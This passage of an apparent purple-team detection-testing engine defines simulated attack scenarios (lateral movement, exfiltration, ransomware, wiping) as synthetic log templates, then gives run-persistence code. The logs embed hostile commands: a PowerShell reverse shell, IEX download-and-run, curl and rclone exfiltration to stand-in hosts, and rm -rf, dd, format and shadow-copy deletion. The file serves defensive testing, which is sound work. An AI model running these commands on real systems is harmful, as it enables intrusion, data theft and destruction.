      `{"EventID":4688,"TimeCreated":"2026-05-13T18:30:00Z","Computer":"WIN-WS08","NewProcessName":"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","CommandLine":"powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACcAMQA4ADUALgAyADIAMAAuADEAMAAwAC4AMgAyACcALAA0ADQANAA0ACkA"}`,
      `{"EventID":4103,"TimeCreated":"2026-05-13T18:30:01Z","Computer":"WIN-WS08","ContextInfo":"Runspace ID: 1","ScriptBlockText":"$client = New-Object System.Net.Sockets.TCPClient('192.0.2.220',4444);$stream = $client.GetStream()"}`,
      `{"time":"2026-05-13T18:30:02Z","src":"10.10.1.48","dst":"192.0.2.220","proto":"tcp","dport":4444,"bytes_out":128,"bytes_in":512,"action":"allow"}`,
      `{"EventID":4104,"TimeCreated":"2026-05-13T18:30:03Z","Computer":"WIN-WS08","ScriptBlockText":"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.220/stage2.ps1')"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T18:30:05Z","Computer":"WIN-WS08","NewProcessName":"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","CommandLine":"powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.220/stage2.ps1')"}`,
    ],
    expectedRulePatterns: ["base64", "obfuscation", "encoded command", "powershell", "download string"],
    iocValues: ["192.0.2.220"],
  },

  // ── Lateral Movement ──────────────────────────────────────────────────────

  {
    id: "lat-001",
    name: "Pass-the-Hash",
    description: "Attacker uses a captured NTLM hash to authenticate laterally across multiple hosts.",
    mitreId: "T1550.002",
    tacticId: "TA0008",
    tacticName: "Lateral Movement",
    category: "authentication",
    difficulty: "high",
    logTemplates: [
      `{"EventID":4624,"TimeCreated":"2026-05-13T19:00:00Z","Computer":"WIN-SRV03","SubjectUserName":"administrator","AuthenticationPackageName":"NTLM","LogonType":3,"WorkstationName":"WIN-WS01","IpAddress":"10.10.1.45","KeyLength":"0"}`,
      `{"EventID":4624,"TimeCreated":"2026-05-13T19:00:10Z","Computer":"WIN-SRV04","SubjectUserName":"administrator","AuthenticationPackageName":"NTLM","LogonType":3,"WorkstationName":"WIN-WS01","IpAddress":"10.10.1.45","KeyLength":"0"}`,
      `{"EventID":4624,"TimeCreated":"2026-05-13T19:00:20Z","Computer":"WIN-DC01","SubjectUserName":"administrator","AuthenticationPackageName":"NTLM","LogonType":3,"WorkstationName":"WIN-WS01","IpAddress":"10.10.1.45","KeyLength":"0"}`,
      `{"EventID":4648,"TimeCreated":"2026-05-13T19:00:30Z","Computer":"WIN-WS01","SubjectUserName":"attacker","TargetUserName":"administrator","IpAddress":"10.10.1.45"}`,
      `{"EventID":4771,"TimeCreated":"2026-05-13T19:00:31Z","Computer":"WIN-DC01","AccountName":"administrator","FailureCode":"0x18","IpAddress":"10.10.1.45"}`,
    ],
    expectedRulePatterns: ["pass-the-hash", "ntlm", "lateral movement", "hash authentication"],
    iocValues: ["10.10.1.45"],
  },

  {
    id: "lat-002",
    name: "Lateral Movement via RDP",
    description: "Attacker moves laterally using RDP with compromised credentials.",
    mitreId: "T1021.001",
    tacticId: "TA0008",
    tacticName: "Lateral Movement",
    category: "network",
    difficulty: "low",
    logTemplates: [
      `{"EventID":4624,"TimeCreated":"2026-05-13T19:30:00Z","Computer":"WIN-SRV05","SubjectUserName":"alice","LogonType":10,"IpAddress":"10.10.1.45","ProcessName":"C:\\\\Windows\\\\System32\\\\winlogon.exe"}`,
      `{"EventID":4648,"TimeCreated":"2026-05-13T19:30:01Z","Computer":"WIN-WS01","SubjectUserName":"attacker","TargetUserName":"alice","TargetServerName":"WIN-SRV05","IpAddress":"10.10.1.45"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T19:30:05Z","Computer":"WIN-SRV05","NewProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","ParentProcessName":"C:\\\\Windows\\\\System32\\\\rdpclip.exe"}`,
      `{"time":"2026-05-13T19:30:00Z","src":"10.10.1.45","dst":"10.10.2.20","proto":"tcp","dport":3389,"bytes_out":102400,"bytes_in":204800,"action":"allow"}`,
      `{"time":"2026-05-13T19:30:05Z","src":"10.10.2.20","dst":"10.10.2.30","proto":"tcp","dport":3389,"bytes_out":102400,"action":"allow"}`,
    ],
    // "explicit credentials" credits the 4648 rule: a RunAs/explicit-credential
    // logon (4648) chained to a Type-10 session is THE canonical Windows
    // telemetry for RDP lateral movement, and it is the rule this scenario's
    // own injected events actually fire — the previous pattern list scored the
    // scenario "not detected" while the library was detecting it.
    expectedRulePatterns: ["rdp", "lateral movement", "remote desktop", "logon type 10", "explicit credentials"],
    iocValues: ["10.10.1.45"],
  },

  {
    id: "lat-003",
    name: "WMI Remote Execution",
    description: "Attacker uses WMI to execute commands on a remote host.",
    mitreId: "T1021.006",
    tacticId: "TA0008",
    tacticName: "Lateral Movement",
    category: "network",
    difficulty: "medium",
    logTemplates: [
      `{"EventID":4688,"TimeCreated":"2026-05-13T20:00:00Z","Computer":"WIN-WS01","NewProcessName":"C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe","CommandLine":"wmic /node:10.10.2.30 /user:administrator /password:P@ssw0rd process call create cmd.exe"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T20:00:01Z","Computer":"WIN-SRV06","NewProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","ParentProcessName":"C:\\\\Windows\\\\System32\\\\WmiPrvSE.exe"}`,
      `{"EventID":4624,"TimeCreated":"2026-05-13T20:00:00Z","Computer":"WIN-SRV06","SubjectUserName":"administrator","LogonType":3,"IpAddress":"10.10.1.45","ProcessName":"C:\\\\Windows\\\\system32\\\\svchost.exe"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T20:00:05Z","Computer":"WIN-SRV06","NewProcessName":"C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe","ParentProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","CommandLine":"powershell -enc JABjAGwAaQBlAG4AdAA="}`,
      `{"time":"2026-05-13T20:00:00Z","src":"10.10.1.45","dst":"10.10.2.30","proto":"tcp","dport":135,"bytes_out":1024,"action":"allow"}`,
    ],
    expectedRulePatterns: ["wmi", "lateral movement", "wmiprvse", "wmic"],
    iocValues: ["10.10.1.45"],
  },

  {
    id: "lat-004",
    name: "SMB Lateral Movement (PsExec)",
    description: "Attacker uses PsExec over SMB to achieve remote code execution.",
    mitreId: "T1021.002",
    tacticId: "TA0008",
    tacticName: "Lateral Movement",
    category: "network",
    difficulty: "medium",
    logTemplates: [
      `{"EventID":5145,"TimeCreated":"2026-05-13T20:30:00Z","Computer":"WIN-SRV07","SubjectUserName":"administrator","ShareName":"\\\\\\\\*\\\\ADMIN$","RelativeTargetName":"PSEXESVC.exe","AccessMask":"0x2","IpAddress":"10.10.1.45"}`,
      `{"EventID":7045,"TimeCreated":"2026-05-13T20:30:01Z","Computer":"WIN-SRV07","ServiceName":"PSEXESVC","ImagePath":"C:\\\\Windows\\\\PSEXESVC.exe","AccountName":"LocalSystem"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T20:30:02Z","Computer":"WIN-SRV07","NewProcessName":"C:\\\\Windows\\\\PSEXESVC.exe","SubjectUserName":"SYSTEM"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T20:30:03Z","Computer":"WIN-SRV07","NewProcessName":"C:\\\\Windows\\\\System32\\\\cmd.exe","ParentProcessName":"C:\\\\Windows\\\\PSEXESVC.exe"}`,
      `{"time":"2026-05-13T20:30:00Z","src":"10.10.1.45","dst":"10.10.2.40","proto":"tcp","dport":445,"bytes_out":524288,"action":"allow"}`,
    ],
    expectedRulePatterns: ["psexec", "smb", "lateral movement", "admin share", "psexesvc"],
    iocValues: ["10.10.1.45"],
  },

  // ── Exfiltration ──────────────────────────────────────────────────────────

  {
    id: "exfil-001",
    name: "DNS Tunneling Exfiltration",
    description: "Attacker uses DNS TXT record queries to exfiltrate data in chunks.",
    mitreId: "T1048.003",
    tacticId: "TA0010",
    tacticName: "Exfiltration",
    category: "network",
    difficulty: "high",
    logTemplates: [
      `{"time":"2026-05-13T21:00:00Z","src":"10.10.1.45","dns_query":"aGVsbG8gd29ybGQ.exfil.attacker.example","qtype":"TXT","response":"NXDOMAIN"}`,
      `{"time":"2026-05-13T21:00:01Z","src":"10.10.1.45","dns_query":"dGhpcyBpcyBzZW5zaXRpdmUgZGF0YQ.exfil.attacker.example","qtype":"TXT","response":"NXDOMAIN"}`,
      `{"time":"2026-05-13T21:00:02Z","src":"10.10.1.45","dns_query":"Y29uZmlkZW50aWFsIGRhdGEgY2h1bmsgMw.exfil.attacker.example","qtype":"TXT","response":"NXDOMAIN"}`,
      `{"time":"2026-05-13T21:00:03Z","src":"10.10.1.45","dns_query":"ZmlsZSBjb250ZW50cyBjaHVuayA0.exfil.attacker.example","qtype":"TXT","response":"NXDOMAIN"}`,
      `{"time":"2026-05-13T21:00:04Z","src":"10.10.1.45","dns_query":"bGFzdCBjaHVuayBkb25l.exfil.attacker.example","qtype":"TXT","response":"NXDOMAIN"}`,
      `{"time":"2026-05-13T21:00:05Z","src":"10.10.1.45","dst":"192.0.2.8","proto":"udp","dport":53,"bytes_out":8192,"action":"allow"}`,
    ],
    expectedRulePatterns: ["dns tunnel", "dns exfil", "dns tunneling", "long dns query"],
    iocValues: ["exfil.attacker.example"],
  },

  {
    id: "exfil-002",
    name: "HTTPS Data Exfiltration",
    description: "Attacker uploads stolen files to an external HTTPS endpoint in large POST requests.",
    mitreId: "T1041",
    tacticId: "TA0010",
    tacticName: "Exfiltration",
    category: "network",
    difficulty: "medium",
    logTemplates: [
      `{"time":"2026-05-13T21:30:00Z","src":"10.10.1.45","dst":"198.51.100.99","proto":"tcp","dport":443,"bytes_out":104857600,"bytes_in":512,"action":"allow","app":"ssl","user":"alice"}`,
      `{"time":"2026-05-13T21:30:01Z","src":"10.10.1.45","dst":"198.51.100.99","proto":"tcp","dport":443,"bytes_out":52428800,"bytes_in":256,"action":"allow","app":"ssl","user":"alice"}`,
      `10.10.1.45 - alice [13/May/2026:21:30:00 +0000] "POST /upload HTTP/1.1" 200 512 "-" "curl/7.88.0"`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T21:30:00Z","Computer":"WIN-WS01","NewProcessName":"C:\\\\Windows\\\\System32\\\\curl.exe","CommandLine":"curl -X POST https://198.51.100.99/upload -F file=@C:\\\\Users\\\\alice\\\\Documents\\\\credentials.zip"}`,
      `{"time":"2026-05-13T21:30:05Z","src":"10.10.1.45","dst":"198.51.100.99","proto":"tcp","dport":443,"bytes_out":209715200,"bytes_in":256,"action":"allow"}`,
    ],
    expectedRulePatterns: ["data exfiltration", "large upload", "https exfil", "outbound data"],
    iocValues: ["198.51.100.99"],
  },

  {
    id: "exfil-003",
    name: "Email-Based Exfiltration",
    description: "Attacker sends sensitive files as attachments to an external personal email address.",
    mitreId: "T1048.003",
    tacticId: "TA0010",
    tacticName: "Exfiltration",
    category: "network",
    difficulty: "low",
    logTemplates: [
      `May 13 22:00:00 mailgw postfix/smtp[9901]: A1B2C3D: to=<attacker@gmail.com>, orig_to=<attacker@gmail.com>, relay=gmail-smtp-in.l.google.com[192.0.2.142]:25, delay=0.5, status=sent, size=10485760`,
      `{"time":"2026-05-13T22:00:00Z","src":"10.10.1.45","dst":"192.0.2.142","proto":"tcp","dport":587,"bytes_out":10485760,"action":"allow","user":"alice"}`,
      `{"time":"2026-05-13T22:00:01Z","operation":"SendMail","from":"alice@corp.example","to":"attacker@gmail.com","subject":"Q2 Financial Reports","attachments":["Q2_financials.xlsx","customer_list.csv"],"size":10485760}`,
      `{"time":"2026-05-13T22:00:02Z","operation":"SendMail","from":"alice@corp.example","to":"attacker@gmail.com","subject":"Employee PII Export","attachments":["employees.zip"],"size":5242880}`,
      `{"time":"2026-05-13T22:00:03Z","operation":"SendMail","from":"alice@corp.example","to":"attacker@gmail.com","subject":"Source code backup","attachments":["repo.tar.gz"],"size":52428800}`,
    ],
    expectedRulePatterns: ["email exfil", "external email", "sensitive attachment", "data loss"],
    iocValues: ["attacker@gmail.com", "192.0.2.142"],
  },

  {
    id: "exfil-004",
    name: "Cloud Storage Exfiltration (S3/Mega)",
    description: "Attacker uses rclone or AWS CLI to sync stolen data to a personal cloud storage bucket.",
    mitreId: "T1537",
    tacticId: "TA0010",
    tacticName: "Exfiltration",
    category: "network",
    difficulty: "medium",
    logTemplates: [
      `{"EventID":4688,"TimeCreated":"2026-05-13T22:30:00Z","Computer":"WIN-SRV08","NewProcessName":"C:\\\\ProgramData\\\\rclone\\\\rclone.exe","CommandLine":"rclone copy C:\\\\Data attacker-s3:exfil-bucket --transfers 10"}`,
      `{"time":"2026-05-13T22:30:01Z","src":"10.10.2.50","dst":"192.0.2.52","proto":"tcp","dport":443,"bytes_out":524288000,"bytes_in":2048,"action":"allow","app":"s3"}`,
      `{"time":"2026-05-13T22:30:05Z","src":"10.10.2.50","dst":"192.0.2.52","proto":"tcp","dport":443,"bytes_out":524288000,"bytes_in":2048,"action":"allow","app":"s3"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T22:30:10Z","Computer":"WIN-SRV08","NewProcessName":"C:\\\\ProgramData\\\\rclone\\\\rclone.exe","CommandLine":"rclone copy C:\\\\Secrets attacker-s3:exfil-bucket/secrets --transfers 10"}`,
      `{"time":"2026-05-13T22:30:15Z","src":"10.10.2.50","dst":"192.0.2.52","proto":"tcp","dport":443,"bytes_out":1073741824,"bytes_in":2048,"action":"allow","app":"s3"}`,
    ],
    expectedRulePatterns: ["cloud exfil", "rclone", "s3 upload", "cloud storage exfiltration"],
    iocValues: ["192.0.2.52"],
  },

  // ── Impact ─────────────────────────────────────────────────────────────────

  {
    id: "impact-001",
    name: "Ransomware File Encryption",
    description: "Ransomware renames thousands of files with .locked extension and drops ransom notes.",
    mitreId: "T1486",
    tacticId: "TA0040",
    tacticName: "Impact",
    category: "malware",
    difficulty: "critical",
    logTemplates: [
      `{"EventID":4663,"TimeCreated":"2026-05-13T23:00:00Z","Computer":"FILE-SRV01","SubjectUserName":"SYSTEM","ObjectName":"C:\\\\Shares\\\\Finance\\\\Q4_report.docx","AccessMask":"0x2","ProcessName":"C:\\\\Windows\\\\System32\\\\svchost.exe"}`,
      `{"EventID":11,"TimeCreated":"2026-05-13T23:00:01Z","Computer":"FILE-SRV01","TargetFilename":"C:\\\\Shares\\\\Finance\\\\Q4_report.docx.locked"}`,
      `{"EventID":11,"TimeCreated":"2026-05-13T23:00:01Z","Computer":"FILE-SRV01","TargetFilename":"C:\\\\Shares\\\\Finance\\\\READ_ME_RANSOM.txt"}`,
      `{"EventID":4663,"TimeCreated":"2026-05-13T23:00:02Z","Computer":"FILE-SRV01","SubjectUserName":"SYSTEM","ObjectName":"C:\\\\Shares\\\\HR\\\\employee_data.xlsx","AccessMask":"0x2","ProcessName":"C:\\\\Windows\\\\System32\\\\svchost.exe"}`,
      `{"EventID":11,"TimeCreated":"2026-05-13T23:00:03Z","Computer":"FILE-SRV01","TargetFilename":"C:\\\\Shares\\\\HR\\\\employee_data.xlsx.locked"}`,
      `{"time":"2026-05-13T23:00:00Z","host":"FILE-SRV01","message":"Mass file rename detected: 1500 files renamed in 3 seconds, pattern *.locked"}`,
      // The per-file rename feed the description promises. A file server's
      // audit stream (FSRM here, the same shape the efficacy corpus uses) emits
      // one line per rename, and the library's volume lane — "Ransomware File
      // Extension Mass Rename", threshold 20 grouped by host, "twenty renames
      // spread over twenty machines is a backup job and twenty on ONE machine
      // is an incident" — exists to count exactly these. Two renames could not
      // reach it, so the scenario never asked the question. Twenty-four files
      // across five shares, all on FILE-SRV01, inside three seconds. None of
      // these lines trips a threshold-1 rule on its own (probed: only the
      // volume rule matches them), so what this adds is the volume signal.
      `<134>May 13 23:00:01 FILE-SRV01 fsrm: C:\\Shares\\Finance\\budget_2026.xlsx renamed to C:\\Shares\\Finance\\budget_2026.xlsx.locked`,
      `<134>May 13 23:00:01 FILE-SRV01 fsrm: C:\\Shares\\Finance\\payroll_may.xlsx renamed to C:\\Shares\\Finance\\payroll_may.xlsx.locked`,
      `<134>May 13 23:00:01 FILE-SRV01 fsrm: C:\\Shares\\Finance\\invoices_apr.pdf renamed to C:\\Shares\\Finance\\invoices_apr.pdf.locked`,
      `<134>May 13 23:00:01 FILE-SRV01 fsrm: C:\\Shares\\Finance\\board_deck.pptx renamed to C:\\Shares\\Finance\\board_deck.pptx.locked`,
      `<134>May 13 23:00:01 FILE-SRV01 fsrm: C:\\Shares\\Finance\\forecast_v3.xlsx renamed to C:\\Shares\\Finance\\forecast_v3.xlsx.locked`,
      `<134>May 13 23:00:01 FILE-SRV01 fsrm: C:\\Shares\\Finance\\audit_workpapers.docx renamed to C:\\Shares\\Finance\\audit_workpapers.docx.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\HR\\benefits_enrollment.pdf renamed to C:\\Shares\\HR\\benefits_enrollment.pdf.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\HR\\org_chart.pptx renamed to C:\\Shares\\HR\\org_chart.pptx.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\HR\\offer_letters.docx renamed to C:\\Shares\\HR\\offer_letters.docx.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\HR\\performance_reviews.docx renamed to C:\\Shares\\HR\\performance_reviews.docx.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\HR\\headcount_plan.xlsx renamed to C:\\Shares\\HR\\headcount_plan.xlsx.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\Legal\\nda_acme.docx renamed to C:\\Shares\\Legal\\nda_acme.docx.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\Legal\\msa_globex.pdf renamed to C:\\Shares\\Legal\\msa_globex.pdf.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\Legal\\litigation_hold.docx renamed to C:\\Shares\\Legal\\litigation_hold.docx.locked`,
      `<134>May 13 23:00:02 FILE-SRV01 fsrm: C:\\Shares\\Legal\\patent_filing.pdf renamed to C:\\Shares\\Legal\\patent_filing.pdf.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Engineering\\roadmap_2026.pptx renamed to C:\\Shares\\Engineering\\roadmap_2026.pptx.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Engineering\\arch_diagram.png renamed to C:\\Shares\\Engineering\\arch_diagram.png.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Engineering\\release_notes.txt renamed to C:\\Shares\\Engineering\\release_notes.txt.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Engineering\\oncall_schedule.xlsx renamed to C:\\Shares\\Engineering\\oncall_schedule.xlsx.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Sales\\pipeline_q2.xlsx renamed to C:\\Shares\\Sales\\pipeline_q2.xlsx.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Sales\\pricing_sheet.pdf renamed to C:\\Shares\\Sales\\pricing_sheet.pdf.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Sales\\customer_list.csv renamed to C:\\Shares\\Sales\\customer_list.csv.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Sales\\renewals.xlsx renamed to C:\\Shares\\Sales\\renewals.xlsx.locked`,
      `<134>May 13 23:00:03 FILE-SRV01 fsrm: C:\\Shares\\Sales\\territory_plan.docx renamed to C:\\Shares\\Sales\\territory_plan.docx.locked`,
    ],
    expectedRulePatterns: ["ransomware", "file encryption", "mass rename", "ransom note"],
    iocValues: [],
  },

  {
    id: "impact-002",
    name: "Data Destruction (rm -rf / format)",
    description: "Attacker destroys critical data by wiping file shares and dropping disk format commands.",
    mitreId: "T1485",
    tacticId: "TA0040",
    tacticName: "Impact",
    category: "malware",
    difficulty: "critical",
    logTemplates: [
      `{"time":"2026-05-13T23:30:00Z","host":"linux-backup","process":"bash","user":"attacker","message":"rm -rf /data/backups/"}`,
      `{"time":"2026-05-13T23:30:01Z","host":"linux-backup","process":"bash","user":"attacker","message":"rm -rf /data/archive/"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T23:30:00Z","Computer":"WIN-SRV09","NewProcessName":"C:\\\\Windows\\\\System32\\\\format.com","CommandLine":"format D: /fs:NTFS /q /y","SubjectUserName":"SYSTEM"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T23:30:01Z","Computer":"WIN-SRV09","NewProcessName":"C:\\\\Windows\\\\System32\\\\cipher.exe","CommandLine":"cipher /w:D:\\\\","SubjectUserName":"SYSTEM"}`,
      `{"time":"2026-05-13T23:30:05Z","host":"linux-backup","process":"bash","user":"attacker","message":"dd if=/dev/zero of=/dev/sdb bs=4M count=1000"}`,
    ],
    expectedRulePatterns: ["data destruction", "wipe", "format", "rm -rf", "dd if=/dev/zero"],
    iocValues: [],
  },

  {
    id: "impact-003",
    name: "Service Disruption — Stop Critical Services",
    description: "Attacker stops critical Windows services (AD, SQL, Exchange) to cause outage.",
    mitreId: "T1489",
    tacticId: "TA0040",
    tacticName: "Impact",
    category: "malware",
    difficulty: "high",
    logTemplates: [
      `{"EventID":7036,"TimeCreated":"2026-05-13T23:45:00Z","Computer":"WIN-DC01","ServiceName":"NTDS","ServiceState":"stopped"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T23:45:00Z","Computer":"WIN-DC01","NewProcessName":"C:\\\\Windows\\\\System32\\\\net.exe","CommandLine":"net stop NTDS /y"}`,
      `{"EventID":7036,"TimeCreated":"2026-05-13T23:45:01Z","Computer":"WIN-DC01","ServiceName":"Kdc","ServiceState":"stopped"}`,
      `{"EventID":7036,"TimeCreated":"2026-05-13T23:45:02Z","Computer":"WIN-SQL01","ServiceName":"MSSQLSERVER","ServiceState":"stopped"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-13T23:45:02Z","Computer":"WIN-SQL01","NewProcessName":"C:\\\\Windows\\\\System32\\\\net.exe","CommandLine":"net stop MSSQLSERVER /y"}`,
    ],
    expectedRulePatterns: ["service stopped", "critical service", "service disruption", "net stop"],
    iocValues: [],
  },

  {
    id: "impact-004",
    name: "Disk Wipe via SDelete / wiper malware",
    description: "Wiper malware overwrites the MBR and systematically destroys the first 512 bytes of every drive.",
    mitreId: "T1561.002",
    tacticId: "TA0040",
    tacticName: "Impact",
    category: "malware",
    difficulty: "critical",
    logTemplates: [
      `{"EventID":4688,"TimeCreated":"2026-05-14T00:00:00Z","Computer":"WIN-WS10","NewProcessName":"C:\\\\ProgramData\\\\sdelete64.exe","CommandLine":"sdelete64.exe -p 3 -r -s C:\\\\","SubjectUserName":"SYSTEM"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-14T00:00:01Z","Computer":"WIN-WS10","NewProcessName":"C:\\\\Windows\\\\System32\\\\diskpart.exe","CommandLine":"diskpart","SubjectUserName":"SYSTEM"}`,
      `{"time":"2026-05-14T00:00:02Z","host":"WIN-WS10","process":"kernel","message":"Raw disk write to \\\\.\\\\PhysicalDrive0 offset 0 (MBR) by process wiper.exe (pid 9999)"}`,
      `{"time":"2026-05-14T00:00:03Z","host":"WIN-WS10","process":"kernel","message":"Volume shadow copy deletion: vssadmin delete shadows /all /quiet"}`,
      `{"EventID":4688,"TimeCreated":"2026-05-14T00:00:04Z","Computer":"WIN-WS10","NewProcessName":"C:\\\\Windows\\\\System32\\\\vssadmin.exe","CommandLine":"vssadmin delete shadows /all /quiet","SubjectUserName":"SYSTEM"}`,
    ],
    expectedRulePatterns: ["disk wipe", "mbr", "sdelete", "vss delete", "shadow copy"],
    iocValues: [],
  },
];

// ── Run store ──────────────────────────────────────────────────────────────────
//
// B48-UI-P1-04: production starts one Node worker per CPU behind a shared port,
// so the worker that accepts POST /api/purple-team/run is routinely NOT the
// worker that serves the browser's GET /runs/:id polls. A module-local Map made
// every cross-worker poll a 404 and the UI showed no history at all. The
// durable purple_team_runs table is therefore the authoritative store; the Map
// below survives only as (a) the owning worker's live-progress cache — per-
// scenario results land here between DB checkpoints — and (b) a degraded mode
// for an un-migrated database, which restores exactly the old single-worker
// behaviour instead of failing the feature outright.

const MAX_STORED_RUNS = 100;
const simulationRuns = new Map<string, SimulationRun>();

// A run's background loop is bounded (~14 min worst case: every scenario at the
// 30 s max delay). A row still `running` well past that means the worker that
// owned it died mid-run — reconcile it to `failed` rather than presenting a
// forever-running ghost (which would also wedge the one-run-per-tenant gate).
const RUN_STALE_MS = 30 * 60 * 1000;

type PurpleTeamRunRow = typeof purpleTeamRuns.$inferSelect;

function runToRow(run: SimulationRun) {
  return {
    id: run.id,
    tenantId: run.tenantId,
    status: run.status,
    scenarioIds: run.scenarioIds,
    results: run.results,
    overallCoverageScore: run.overallCoverageScore,
    totalScenariosRun: run.totalScenariosRun,
    logsInjected: run.logsInjected,
    detectedCount: run.detectedCount,
    missedCount: run.missedCount,
    partialCount: run.partialCount,
    error: run.error ?? null,
    startedAt: run.startedAt,
    completedAt: run.completedAt ?? null,
  };
}

function rowToRun(row: PurpleTeamRunRow): SimulationRun {
  const startedAt = row.startedAt instanceof Date ? row.startedAt : new Date(row.startedAt as any);
  let status = row.status as SimulationRun["status"];
  let error = row.error ?? undefined;
  let completedAt = row.completedAt ?? undefined;
  if (status === "running" && Date.now() - startedAt.getTime() > RUN_STALE_MS) {
    status = "failed";
    error = "Run exceeded the maximum simulation window without completing (owning worker lost)";
    completedAt = new Date(startedAt.getTime() + RUN_STALE_MS);
    // Best-effort write-back so the reconciliation sticks (and unblocks the
    // active-run gate); losing the race to another reader is harmless.
    db.update(purpleTeamRuns)
      .set({ status: "failed", error, completedAt })
      .where(and(eq(purpleTeamRuns.id, row.id), eq(purpleTeamRuns.status, "running")))
      .catch(() => {});
  }
  return {
    id: row.id,
    tenantId: row.tenantId,
    scenarioIds: (row.scenarioIds as string[]) ?? [],
    status,
    startedAt,
    completedAt: completedAt ?? undefined,
    results: (row.results as ScenarioResult[]) ?? [],
    overallCoverageScore: row.overallCoverageScore,
    totalScenariosRun: row.totalScenariosRun,
    logsInjected: row.logsInjected,
    detectedCount: row.detectedCount,
    missedCount: row.missedCount,
    partialCount: row.partialCount,
    ...(error ? { error } : {}),
  };
}

/**
 * Insert the durable `running` row for a run. The route calls this BEFORE
 * sending its 202, so by the time any worker sees the poll URL the run exists
 * for all of them. Returns false (and logs) on an un-migrated/unreachable DB —
 * the caller proceeds in degraded in-memory mode rather than refusing the run.
 */
export async function createRunRecord(runId: string, tenantId: string, scenarioIds: string[]): Promise<boolean> {
  try {
    await db.insert(purpleTeamRuns).values({
      id: runId,
      tenantId,
      status: "running",
      scenarioIds,
      totalScenariosRun: scenarioIds.length,
      startedAt: new Date(),
    }).onConflictDoNothing();
    return true;
  } catch (err: any) {
    log.warn(`purple_team_runs insert failed — run ${runId} degrades to in-memory state: ${err?.message ?? String(err)}`);
    return false;
  }
}

/**
 * Mark a pre-created run row failed when its simulation never got underway
 * (e.g. the engine rejected the launch after the route already inserted the
 * `running` row). Without this the orphaned row would hold the cluster-wide
 * one-run-per-tenant gate closed until the stale-run reconciliation.
 */
export async function markRunFailed(runId: string, error: string): Promise<void> {
  try {
    await db.update(purpleTeamRuns)
      .set({ status: "failed", error, completedAt: new Date() })
      .where(and(eq(purpleTeamRuns.id, runId), eq(purpleTeamRuns.status, "running")));
  } catch {
    // Degraded mode — nothing durable to reconcile.
  }
}

/** Upsert the run's current state (progress checkpoint / completion / failure). */
async function persistRun(run: SimulationRun): Promise<void> {
  try {
    const row = runToRow(run);
    const { id: _id, tenantId: _t, startedAt: _s, ...updatable } = row;
    await db.insert(purpleTeamRuns).values(row)
      .onConflictDoUpdate({ target: purpleTeamRuns.id, set: updatable });
  } catch (err: any) {
    log.warn(`purple_team_runs update failed for ${run.id} — cross-worker polls may lag: ${err?.message ?? String(err)}`);
  }
}

/** Trim a tenant's durable history to the newest MAX_STORED_RUNS rows. */
async function pruneDurableRuns(tenantId: string): Promise<void> {
  try {
    await db.execute(sql`
      DELETE FROM purple_team_runs
      WHERE tenant_id = ${tenantId}
        AND id NOT IN (
          SELECT id FROM purple_team_runs
          WHERE tenant_id = ${tenantId}
          ORDER BY started_at DESC
          LIMIT ${MAX_STORED_RUNS}
        )`);
  } catch {
    // History trimming is housekeeping — never let it affect a run.
  }
}

function pruneRunStore(): void {
  if (simulationRuns.size >= MAX_STORED_RUNS) {
    // Remove the oldest entry (Map insertion order is preserved)
    const oldestKey = simulationRuns.keys().next().value;
    if (oldestKey) simulationRuns.delete(oldestKey);
  }
}

// ── Public query functions ─────────────────────────────────────────────────────

export function getAllScenarios(): PurpleTeamScenario[] {
  return SCENARIOS;
}

export function getScenarioById(id: string): PurpleTeamScenario | undefined {
  return SCENARIOS.find((s) => s.id === id);
}

export function getScenariosByTactic(tacticId: string): PurpleTeamScenario[] {
  return SCENARIOS.filter((s) => s.tacticId === tacticId);
}

